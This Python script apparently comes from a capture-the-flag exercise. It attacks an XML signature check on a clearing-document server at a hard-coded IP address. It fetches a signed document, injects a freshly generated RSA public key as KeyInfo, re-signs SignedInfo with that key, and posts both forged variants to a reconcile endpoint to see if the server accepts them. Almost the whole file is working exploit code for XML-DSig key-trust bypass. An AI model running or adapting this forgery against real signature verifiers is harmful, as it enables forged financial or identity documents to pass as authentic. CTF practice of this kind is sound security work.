#!/usr/bin/env python3
"""ALT-009: KeyInfo trust boundary differential on organizer CTF only.
One source GET, two reconcile POSTs. No release, no commit, no receipt scan.
Private RSA key generated ephemerally in RAM, not written to disk or logs.
Requires lxml and cryptography.
"""
import base64,datetime as dt,hashlib,json,re,time
import urllib.request,urllib.error
from lxml import etree
from cryptography.hazmat.primitives.asymmetric import rsa,padding
from cryptography.hazmat.primitives import hashes

BASE="http://89.108.127.99:8097"
DOC="/api/documents/CLR-2610-071.xml"
RECON="/api/imports/reconcile"
M_NS="urn:meridian:clearing:2024"
DS_NS="http://www.w3.org/2000/09/xmldsig#"
NS={"m":M_NS,"ds":DS_NS}

def req(path,body=None):
    r=urllib.request.Request(BASE+path,method="POST" if body is not None else "GET",
       data=body,headers={"User-Agent":"Meridian-CTF-ALT009/1.0",
       **({"Content-Type":"application/xml"} if body is not None else {})})
    opener=urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(r,timeout=12) as res:return res.status,res.read(120001)
    except urllib.error.HTTPError as ex:return ex.code,ex.read(120001)

def sanitized(raw):
    try:o=json.loads(raw)
    except ValueError:return {"json":False,"body_bytes":len(raw)}
    if not isinstance(o,dict):return {"json":True,"type":type(o).__name__}
    detail=re.sub(r"CTF365\\{[^}]*\\}","[redacted]",str(o.get("detail",""))[:160])
    return {"ok":o.get("ok"),"error":str(o.get("error",""))[:90],
            "detail":detail,"token_returned":bool(o.get("reconciliation_token"))}

def prepare(source):
    parser=etree.XMLParser(load_dtd=False,resolve_entities=False,no_network=True)
    root=etree.fromstring(source,parser)
    si=root.xpath(".//ds:Signature/ds:SignedInfo",namespaces=NS)
    signed=root.xpath("//*[@Id='INST-071-A']")
    dig=root.xpath(".//ds:Signature/ds:SignedInfo/ds:Reference/ds:DigestValue/text()",namespaces=NS)
    if len(si)!=1 or len(signed)!=1 or len(dig)!=1:raise ValueError("Unexpected signed document shape")
    canon_si=etree.tostring(si[0],method="c14n",exclusive=True,with_comments=False)
    canon_inst=etree.tostring(signed[0],method="c14n",exclusive=True,with_comments=False)
    calc=base64.b64encode(hashlib.sha256(canon_inst).digest()).decode()
    if calc!=dig[0]:raise ValueError("Original signed-reference digest failed offline check")
    key=rsa.generate_private_key(public_exponent=65537,key_size=2048)
    pub=key.public_key().public_numbers()
    def b64(n):return base64.b64encode(n.to_bytes((n.bit_length()+7)//8,"big")).decode()
    keyinfo=("<ds:KeyInfo><ds:KeyValue><ds:RSAKeyValue>"
             "<ds:Modulus>"+b64(pub.n)+"</ds:Modulus>"
             "<ds:Exponent>"+b64(pub.e)+"</ds:Exponent>"
             "</ds:RSAKeyValue></ds:KeyValue></ds:KeyInfo>").encode()
    original_sig=re.search(rb"<ds:SignatureValue>([^<]+)</ds:SignatureValue>",source)
    if not original_sig or source.count(b"</ds:SignatureValue>")!=1:raise ValueError("Invalid source signature shape")
    with_keyinfo=source.replace(b"</ds:SignatureValue>",b"</ds:SignatureValue>"+keyinfo,1)
    new_signature=base64.b64encode(key.sign(canon_si,padding.PKCS1v15(),hashes.SHA256()))
    self_signed=with_keyinfo.replace(original_sig.group(1),new_signature,1)
    key.public_key().verify(base64.b64decode(new_signature),canon_si,padding.PKCS1v15(),hashes.SHA256())
    for xml in (with_keyinfo,self_signed):
        tree=etree.fromstring(xml,parser)
        inst=tree.xpath("//*[@Id='INST-071-A']")[0]
        if etree.tostring(inst,method="c14n",exclusive=True,with_comments=False)!=canon_inst:raise ValueError("Signed node changed")
        inf=tree.xpath(".//ds:SignedInfo",namespaces=NS)[0]
        if etree.tostring(inf,method="c14n",exclusive=True,with_comments=False)!=canon_si:raise ValueError("SignedInfo changed")
    return [("original_signature_with_foreign_keyinfo",with_keyinfo),
            ("self_signed_with_foreign_keyinfo",self_signed)]

def main():
    report={"experiment":"E-ALT-009","utc":dt.datetime.now(dt.timezone.utc).isoformat(),"results":[],
            "target_requests":0,"only_reconcile":True,"flag_found":False}
    try:
        status,src=req(DOC)
        report["target_requests"]+=1
        report["source"]={"status":status,"bytes":len(src),"sha256":hashlib.sha256(src).hexdigest()}
        if status!=200:raise ValueError("Official XML GET was not 200")
        cases=prepare(src)
        report["local_crypto_check"]="passed; signed-reference digest unchanged, self-signature verifies under generated key"
        for name,payload in cases:
            time.sleep(2.5)
            code,raw=req(RECON,payload)
            report["target_requests"]+=1
            row={"name":name,"http":code,**sanitized(raw)}
            report["results"].append(row)
            if code==429 or row.get("token_returned"):break
    except Exception as e:
        report["error_type"]=type(e).__name__
        report["error_note"]=str(e)[:120]
    print(json.dumps(report,indent=2,ensure_ascii=False))
    open("meridian_alt09_summary.json","w").write(json.dumps(report,indent=2,ensure_ascii=False)+"\n")
    return 0
if __name__=="__main__":raise SystemExit(main())
